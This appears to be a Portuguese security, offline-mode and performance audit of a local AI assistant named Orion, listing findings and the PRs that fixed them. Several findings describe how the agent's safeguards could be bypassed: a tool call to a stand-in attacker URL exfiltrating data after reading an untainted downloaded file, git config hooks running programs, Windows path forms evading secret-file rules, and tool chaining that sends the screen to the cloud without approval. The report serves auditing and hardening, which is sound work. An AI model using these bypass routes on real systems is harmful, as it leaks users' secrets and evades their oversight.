# Auditoria final: segurança, offline e desempenho (F27.01 a F27.03)

> 19/12/2026. Feita na nuvem, em Linux (4 vCPU, 15 GB), sobre a `main` em `1e3a3cd` (#297). Nada foi testado num Windows real: o que depende do Windows está marcado e tem roteiro no fim.

## Resumo

| | Resultado |
|---|---|
| **F27.01 Segurança** | 25 achados conferidos no código: 5 altos, 9 médios, 7 baixos e 4 informativos. Os 5 altos e 9 dos outros estão corrigidos em 3 PRs; os 7 restantes, em mais 5 (#314, #315, #316, #319 e #320). |
| **F27.02 Offline** | Antes: **não** dava para operar sem saída, nem só com o modelo local (vault e atualizador saíam sozinhos). Agora: modo offline (`ORION_OFFLINE=true`) com barreira em toda saída; provado com socket e com `strace`: **0 conexões para fora**. |
| **F27.03 Desempenho** | Núcleo no Linux: abre em 0,1 s, 81 MB parado, 84 MB depois de 20 conversas, 5 ms do pedido ao primeiro texto, CPU parado ~0%. A janela abre em 0,5 s. A meta (abrir em menos de 1 s) passa no Linux; a de memória (menos de 60 MB, do spike do iced) não vale mais para o app em WebView. A medida que conta é a do Windows, com o roteiro deste arquivo. |

Os achados mais graves, todos corrigidos nos PRs:

1. **Repositório baixado executava programa sem cartão (alta).** `git status` e `git diff` rodam o `core.fsmonitor` e o filtro `clean` do `.git/config` do repositório. Abrir um projeto no painel, `consultar_git` ou `git status` pelo terminal do modelo bastava. Reproduzido com Git 2.43. **#305** (ferramentas e painel) e **#310** (shell).
2. **Arquivo lido não contaminava a sessão (alta, abre a exfiltração).** Um `.md` baixado lido por `ler_arquivo` deixava a sessão "limpa", e a `buscar_url("https://atacante/?d=...")` seguinte rodava sem cartão. **#310**.
3. **Tela inteira ia ao provedor de visão sem aval (alta).** `capturar_tela` (escrita) seguido de `analisar_imagem` (leitura) fazia o mesmo que `explicar_tela`, que confirma. **#310**.
4. **Caminhos do Windows furavam pasta bloqueada, pasta do sistema e regra de segredo (alta, só Windows).** `\\?\C:\...`, `\\.\C:\...`, `\\localhost\c$\...`, nome 8.3, `.env::$DATA`, `id_rsa.`. **#310**.
5. **Auto-modificação sem a confirmação específica sob a autorização persistente (alta).** Gravar o `mcp.json` (programas que o Orion sobe e as classes deles) ou apagar o código pelo shell passava; no app instalado a raiz protegida nem existia. **#310**.

## PRs

| PR | O que fecha | Mexe no núcleo? |
|---|---|---|
| #305 | Git "só leitura" recusa repositório cuja config roda programa | Não |
| #307 | netguard (NAT64, 6to4, site-local, proxy), bind em `0`/`::0`, ambiente do yt-dlp e ffmpeg | Não |
| #310 | Classes de risco, shell, caminhos do Windows, auto-modificação, pasta de trabalho | **Sim: precisa da sua aprovação** |
| #312 | Modo offline (F27.02) | Não |
| este | Relatório, saídas do `ARQUITETURA.md`, roadmap, CHANGELOG e scripts de medição | Não |

Ordem sugerida de merge: #305, #307, #310, #312 e este por último. #307 e #312 conflitam só no fim dos testes de `orion-core/src/config.rs`.

## F27.01: segurança

### Como foi feito

Duas leituras independentes do código, uma do motor (`orion-policy` e onde ele é chamado) e outra da superfície (cada ferramenta registrada, MCP, Telegram, rotas, netguard, processos filhos), cada uma contra os princípios do `REGRAS.md`. Cada achado foi conferido de novo no código antes de entrar aqui; os de Git foram reproduzidos. Os do Windows foram conferidos pela semântica do Win32 e do `std`, sem rodar no Windows.

### Achados

| ID | Gravidade | Achado | Onde | Estado |
|---|---|---|---|---|
| A1 | alta | Ferramentas de Git "só leitura" e o `git status` do painel rodavam filtro, textconv e include do `.git/config` do repositório | `tools/system_tools.rs`, `development.rs`, `janela_trabalho.rs` | #305 |
| A2 | alta | `git status/diff/log/show` pelo `executar_comando` contavam como leitura provada e rodavam o `fsmonitor` | `orion-policy/src/shell.rs` | #310 |
| A3 | alta | `capturar_tela` (escrita) + `analisar_imagem` (leitura) mandavam a tela à nuvem sem cartão; `transcrever_audio` subia qualquer áudio | `orion-policy/src/classes.rs` | #310 |
| A4 | alta | `\\?\`, `\\.\`, UNC e 8.3 passavam por pasta bloqueada, sistema e raiz protegida (Windows) | `orion-policy/src/paths.rs` | #310 |
| A5 | alta | Auto-modificação dispensada pela autorização persistente (shell, `mcp.json`, app instalado) | `orion-policy/src/engine.rs`, `config::project_root` | #310 |
| M1 | média | `ler_arquivo`, `status_processo_bg` não contaminavam a sessão | `classes.rs` | #310 |
| M2 | média | `.env::$DATA`, `id_rsa.` e `.ssh.\config` liam segredo sem cartão (Windows) | `paths.rs` | #310 |
| M3 | média | Shell de leitura provada com caminho de rede (`Test-Path \\host\x`, vaza DNS e hash NTLM), curinga (`gc .en?`) e segredos fora da lista (`.pem`, `.kube`) | `shell.rs` | #310 |
| M4 | média | Pasta de trabalho do shell, do processo e do `delegar` fora da política | `engine.rs` | #310 |
| M5 | média | Credenciais das CLIs (`.claude/.credentials.json`, `.codex/auth.json`, `gh/hosts.yml`, gcloud, Azure) liam sem cartão | `paths.rs` | #310 |
| M6 | média | Navegador guiado: o Orion confere o host, mas o Chrome resolve o DNS de novo (rebinding) | `tools/navegador.rs` | **corrigido no #320** (proxy local que conecta no IP conferido) |
| M7 | média | Revisão do commit (F11.06) só olha o `executar_comando` e falha aberta (`iniciar_processo_bg`, `cmd /c git commit`, `--git-dir`) | `agent.rs`, `commit_review.rs` | **corrigido no #316** (toda ferramenta de comando; commit sem revisão pede cartão) |
| M8 | média | Audit guarda até 500 caracteres de argumento sem mascarar PEM, `Bearer`, URL com senha; `consultar_audit_log` (leitura) devolve argumentos de todas as sessões e projetos | `audit.rs`, `tools/ops_tools.rs` | **corrigido no #319** (núcleo; PEM, Bearer, senha em URL; `consultar_audit_log` só com nomes) |
| M9 | média | Pânico não corta o chat com provedores na nuvem, a busca por embeddings nem o Telegram, embora o `/panico` diga "corta rede" | `agent.rs`, `orion-store/src/search.rs` | **corrigido no #315** (escolha do Antônio: só o modelo local responde; busca só por palavra; Telegram só aceita `/panico`) |
| B1 | baixa | netguard aceitava NAT64 (`64:ff9b::7f00:1`), 6to4 e site-local; com proxy, o IP conferido não era o usado | `orion-ai/src/netguard.rs` | #307 |
| B2 | baixa | `ORION_HOST=0`, `0.0`, `::0` escutavam em todas as interfaces sem `ORION_ALLOW_PUBLIC_BIND` | `config.rs` | #307 |
| B3 | baixa | yt-dlp, ffmpeg e o git do painel herdavam variáveis com segredo | `media_transcribe.rs`, `janela_trabalho.rs` | #307, #305 |
| B4 | baixa | `iniciar_vigilancia_pasta` sem caminho declarado; `converter_arquivo` lia origem secreta sem cartão; gravar em `.git`, `.vscode`, `.hta`, `.url`, `.scf` não confirmava | `classes.rs`, `engine.rs`, `paths.rs` | #310 |
| B5 | baixa | Resultado de ferramenta MCP não contamina a sessão por padrão (`external: false`) | `mcp_client.rs` | **corrigido no #314** (contamina por padrão; `confiavel: true` desliga) |
| B6 | baixa | Pânico não corta ferramentas de escrita que usam rede (`notificar_celular`, `gerar_imagem`) | `agent.rs` | **corrigido no #314** |
| B7 | baixa | `delegar` repassa às CLIs variáveis com segredo que não começam por `ORION_` | `orion-ai/src/delegate.rs` | **corrigido no #314** (só o login das próprias CLIs passa) |
| I1 | info | `executar_skill_script` roda os `scripts/` de skill revisada; o `REGRAS.md` diz que `scripts/` nunca roda | `extensions/skill_runtime.rs` | decidido em 25/12/2026: mudar o texto (#354) |
| I2 | info | 16 classes sem ferramenta (`ler_emails`, `criar_enxame`...) | `classes.rs` | corrigido em 25/12/2026 |
| I3 | info | `approval_ttl_s` sem teto (a REGRAS diz 10 min) e no relógio de parede | `config.rs` | corrigido em 25/12/2026 |
| I4 | info | O instalador oferece "Enviar relatório de falhas", mas nada lê nem envia isso | `orion-setup/src/ui/mod.rs` | corrigido em 25/12/2026 (opção retirada) |

### Cobertura por classe

| Classe ou marca | Verificado | Estado depois dos PRs |
|---|---|---|
| `read` | roda direto; com caminho, passa pela regra de segredo | ok (M2 e M5 fechados) |
| `write` | audit; confirma após conteúdo externo; caminho por raiz, sistema, sensível e pastas confiáveis | ok (A4, B4 fechados) |
| `exec` | sem comando confirma sempre; com comando, lista positiva; pasta bloqueada confirma todo shell | ok (A2, M3, M4 fechados) |
| `destructive` | confirma sempre (só a autorização persistente dispensa, como a REGRAS diz) | ok |
| ferramenta sem registro ou sem classe | negada | ok |
| `external` (contaminação) | marca a sessão; sobrevive a reinício pelo `taint:<sessão>` | ok (M1 fechado; B5 no #314) |
| `egress` | com sessão contaminada confirma, com a URL inteira | ok |
| `require_confirmation` | confirma sempre fora da autorização persistente | ok |
| aprovações | sessão, hash dos argumentos, vínculo, uso único, prazo; o modelo não chega ao `decide` | ok |
| audit que falha | nega o que não é leitura | ok |
| pânico | corta exec, destrutiva, external, egress e sem classe | ok (M9 no #315, B6 no #314) |
| MCP | classe do `mcp.json` (padrão exec), servidor sem segredos, descrição fixada | ok (B5 no #314) |
| Telegram | só conversa privada da lista; aprovação só por botão do cartão; token fora de log | ok |
| rotas | todas com login, salvo saúde, login e callback OAuth (validado por `state`); `/imagens` por regex; upload com limite | ok |

## F27.02: operação 100% offline

### Antes

Não havia interruptor de rede. Com **só o modelo local** configurado, duas saídas aconteciam sozinhas: a sincronização do vault com o GitHub (ligada por padrão, ao abrir, a cada 15 minutos e ao fechar, se o vault tem `origin`) e a checagem diária de atualização (tarefa do Windows como SYSTEM, sem opção na tela, fora do registro de saídas). Clientes HTTP nascem em 22 lugares do código, e mais uns 10 tipos de processo filho saem para a rede por conta própria (git, CLIs, edge-tts, yt-dlp, MCP, Chrome).

### Mapa das saídas

Resumo do que o código faz hoje (arquivo:linha conferidos em `1e3a3cd`). **Padrão** = ligado numa instalação nova; **Pânico** = o pânico corta; **Registro** = grava em `external_calls`.

| Saída | Dispara | Padrão | Pânico | Registro | No modo offline |
|---|---|---|---|---|---|
| Atualizador (github.com, `orion-updater`) | tarefa diária do Windows, 12:30, como SYSTEM | **sim** | não | não | não confere o feed |
| Sincronização do vault (`origin`, em geral github.com) | ao abrir, a cada 15 min, ao fechar, ao gravar nota | **sim**, se o vault tem `origin` | o laço sim; "Sincronizar agora" e o push de nota não | não | só commit local |
| Provedores de chat (~20) | todo turno | não, sem chave | **não** | sim | só loopback |
| Embeddings (Gemini, Jina, Voyage, Cohere) | job e **toda busca na memória** | não, sem chave (a chave do Gemini do chat basta) | job sim; busca **não** | sim | desligados |
| Telegram (polling, envio, 2FA) | contínuo | não, sem token | **não** (de propósito, para `/panico sair`) | envio sim | desligado, também o 2FA |
| Fala (Gemini TTS padrão; edge-tts e ElevenLabs) | resposta falada | não (voz desligada) | sim | sim | desligada |
| Transcrição por provedor | voz, áudio do Telegram | não | sim | sim | só Whisper local |
| Ferramentas web, navegador guiado, ler depois, monitor de preço | o modelo ou um job | não | sim | o navegador não | recusadas |
| GitHub (aba do painel), clone de projeto | clique | não | sim | sim | recusados |
| CLIs da assinatura, nuvem, visão por CLI | `delegar`, Maestro, canvas | não, sem CLI | sim | sim | recusadas |
| MCP (stdio e HTTP), OAuth de MCP | ao abrir e por chamada | não, sem `mcp.json` | ferramentas sim | só HTTP | MCP desligado |
| Catálogo de plugins | abrir o catálogo | não | **não** | sim | desligado |
| Download de modelos no app | clique | não | **não** | não | recusado |
| Google Drive (backup) | diário | não | sim | não | recusado |
| Teste de chave no 1º uso | botão | não | — | não | recusado |
| Open-Meteo no briefing | briefing | não | sim | sim | desligado |

Sem saída: a interface (fonte embutida, sem CDN), o `orion doctor` (só loopback) e o servidor HTTP (só com a feature `http`).

### O modo offline (#312)

`ORION_OFFLINE=true` no `.env` ou no ambiente. Duas camadas:

1. **Configuração** desliga o que manda dado para fora, e o que as Configurações ou o primeiro uso gravaram não religa nada disso.
2. **Barreira** (`orion_ai::rede`): todo cliente que fala com fora pergunta antes de conectar e antes do DNS; só loopback passa. Git do vault sem fetch, push, ls-remote nem clone. O atualizador lê `offline` do `update.json`.

Continua: modelo local (embarcado ou Ollama em loopback), Whisper, OCR, câmera e visão locais, memória, vault, ferramentas do computador.

Limites, ditos às claras:
- um comando de shell que você aprova (ou que roda sob a autorização persistente) pode usar a rede por conta própria, como `curl`: o modo offline cobre o que o Orion inicia;
- o WebView2 do Windows pode ter tráfego próprio da Microsoft (atualização, SmartScreen): fica fora do código do Orion, e o roteiro do Windows mostra se ele aparece;
- ainda não há chave na tela; liga pelo `.env`.

### Prova

**1. Teste com sockets** (`orion-ai/tests/offline.rs`, no #312). Um servidor escuta no IP de rede da máquina, não no loopback, e conta conexões. Gateway, netguard, embeddings e transcrição apontam para ele com o modo offline ligado. Resultado: **0 conexões**, recusa imediata, nenhum DNS consultado (um nome `.invalid` é recusado como offline, não como "não resolve"), e o endpoint de loopback (modelo local) responde o chat.

**2. O Orion inteiro dentro do `strace`** (`scripts/medir_f27.py --strace`). Build de release, `orion serve`, todo `connect`, `sendto` e `sendmsg` do processo e dos filhos. O "provedor de nuvem" e o remoto do vault apontam para `192.0.2.1` (endereço de documentação, que não leva a ninguém), para enxergar a tentativa sem falar com terceiros.

| Cenário | Conversas | Conexões em loopback | Conexões para fora |
|---|---|---|---|
| Offline, modelo local e vault com remoto | 3 de 3 respondidas | 3 | **0** |
| Sem offline, provedor e vault "na nuvem" | 0 (sem rede) | 0 | **4** (3 do chat, 1 do vault) |
| O mesmo, com offline | 0 (sem modelo, resposta 503) | 0 | **0** |

**3. A janela no Linux** (WebKitGTK sob Xvfb), offline por 25 s: 1 conexão, em loopback; **0 para fora**, contando os processos do WebKit.

O que fica para o Windows: o WebView2 e o Edge têm processos próprios da Microsoft. O roteiro abaixo anota toda conexão TCP do `orion.exe` e dos filhos dele.

## F27.03: latência e consumo

### Linux (nuvem)

Build de release (`lto = "fat"`), `orion serve` com SQLCipher, LLM falso em loopback no papel do modelo local (ele responde na hora, então o que sobra é o tempo do Orion: política, memória, banco, prompt). `scripts/medir_f27.py --turnos 20 --parado 15`.

| Medida | Linux | Meta |
|---|---|---|
| Abertura do núcleo (processo até `/health`) | **0,11 s** | — |
| Abertura da janela (até a janela aparecer, primeiro uso) | **0,52 s** (3 de 3) | < 1 s (F00.14) |
| Memória do núcleo, parado | **80,6 MB** | — |
| Memória do núcleo depois de 20 conversas | **84,0 MB** (pico 84,0) | sem crescer a cada conversa |
| Pedido até o primeiro texto (mediana / p95) | **5,2 ms / 8,8 ms** | — |
| CPU do núcleo parado (antes / depois das conversas) | **0,0% / 0,07%** de 1 núcleo | ~0 |
| Executável `orion` | 80 MB (`orion-llama`: 0,3 MB) | — |

Leitura:
- O núcleo é leve e não vaza memória nas conversas (+3,4 MB em 20 turnos, nenhum crescimento depois).
- A janela no Linux usa o WebKitGTK sem GPU e não diz nada do Windows: 54 + 174 MB nos dois processos do Orion e 443 MB no processo de desenho do WebKit. **Achado:** na tela do primeiro uso, o céu animado ocupa **2,8 núcleos** com desenho por software; minimizada, cai a 0. Com GPU deve ser bem menos, mas vale conferir no Windows (o roteiro mede a CPU da árvore inteira).
- A meta de memória "< 60 MB" era do spike do iced (F00.14). Com o app em Dioxus/WebView, a memória que conta é a do `orion.exe` mais os processos do WebView2; sugiro fixar uma meta nova depois da medida no Windows.
- **Modelo local não foi medido:** o Hugging Face está fora da rede permitida nesta sessão da nuvem. O roteiro mede no seu PC.

### Roteiro no Windows

No seu PC, com o Orion instalado e fechado, no PowerShell (sem administrador):

1. **Abertura, memória, CPU e conexões:**
   ```
   powershell -ExecutionPolicy Bypass -File scripts\medir_f27_windows.ps1
   ```
   O script abre o Orion, cronometra até a janela, pede para você entrar com a senha, mede memória (o `orion.exe` e os filhos: WebView2, `orion-llama`, ilha) e CPU parado por 60 s, deixa você usar o Orion por 2 minutos (mande umas 10 mensagens, abra a Memória e as Configurações), mede de novo e anota toda conexão TCP para fora da árvore de processos. Grava `orion-f27-<data>.json` na pasta atual.
2. **Modo offline:** ponha `ORION_OFFLINE=true` no `.env` da pasta de dados do Orion e rode o passo 1 de novo. **"Conexões para fora" tem que ser 0.** Se aparecer alguma do `msedgewebview2`, anote: é do WebView2, não do Orion.
3. **Modelo local:** com um GGUF instalado pelo instalador,
   ```
   orion local-test --model "<pasta do modelo>\Qwen3-0.6B-Q8_0.gguf"
   ```
   e, no Gerenciador de Tarefas, o pico de memória do `orion-llama.exe` (tem que ficar abaixo de 30% da RAM) e se ele some ao terminar.
4. **Anote no fim deste arquivo:** versão do Windows, processador, RAM, GPU e os números do JSON.

## Pendências

Os 7 achados que faltavam (M6 a M9, B5 a B7) foram corrigidos no mesmo dia, nos PRs #314, #315, #316, #319 e #320. Resta:

1. **I1:** decidido em 25/12/2026. A regra passa a dizer que `scripts/` só roda fora do Windows, de fonte confiável e com aprovação a cada vez, e o código passa a cumprir isso mesmo com a autorização persistente (#354).
2. **Modo offline na tela:** hoje liga pelo `.env`. Uma chave em Configurações › Geral e um selo "offline" na barra são o próximo passo, se você quiser.
3. **Windows real:** rodar o roteiro acima; a normalização de caminhos do #310 (8.3, junção) só roda lá.

## Revisão de 25/12/2026

Os 7 achados foram conferidos de novo no código (`a0aa22c`): todos corrigidos. A busca pelas mesmas falhas em outros lugares, incluindo o que entrou depois da auditoria (#317 a #347), achou estas, corrigidas em conjunto:

| ID | Gravidade | Achado | Correção |
|---|---|---|---|
| V1 | alta | O A1 valia só para a config do repositório de cima. Com um submódulo dentro, `git status` e `git diff` entram nele e rodam o filtro da config **dele**. Abrir o projeto no painel bastava, sem cartão. Reproduzido com Git 2.43. | `--ignore-submodules=dirty` no painel e no `consultar_git` |
| V2 | alta | Num clone parcial em que falta um objeto, `git diff` busca no remoto e roda o `remote.<nome>.uploadpack` ou o `ext::<programa>` da config do repositório. Reproduzido. | `uploadpack`, `receivepack` e `vcs` recusam o repositório; `-c protocol.ext.allow=never` e `credential.helper=` em toda leitura |
| V3 | média | "Posso desligar?" e o diário rodavam `git` direto nas pastas de `ORION_REPOS`: sem a recusa do A1 e com as variáveis de segredo do Orion no processo filho. | `git_seguro::ler`, um caminho só |
| V4 | baixa | A nuvem do Claude e do Codex repassava à CLI segredos que não começam por `ORION_` (o mesmo do B7). | a lista do `delegar` |
| V5 | baixa | No pânico ficavam `consultar_clima` (Open-Meteo), ferramenta MCP `confiavel` de leitura e os botões de conectar e testar o Home Assistant. | cortados |
| V6 | baixa | No modo offline ainda saíam o Home Assistant, o teste de conexão do `diagnosticar_rede` e o "Sincronizar agora" entre PCs. | barreira de `orion_ai::rede` |

Informativos fechados: I2 (as 16 classes sem ferramenta saíram), I3 (aprovação vale no máximo 10 minutos, e vence se o relógio do sistema voltar) e I4 (o instalador não oferece mais o relatório de falhas). O I1 foi decidido no mesmo dia (#354).
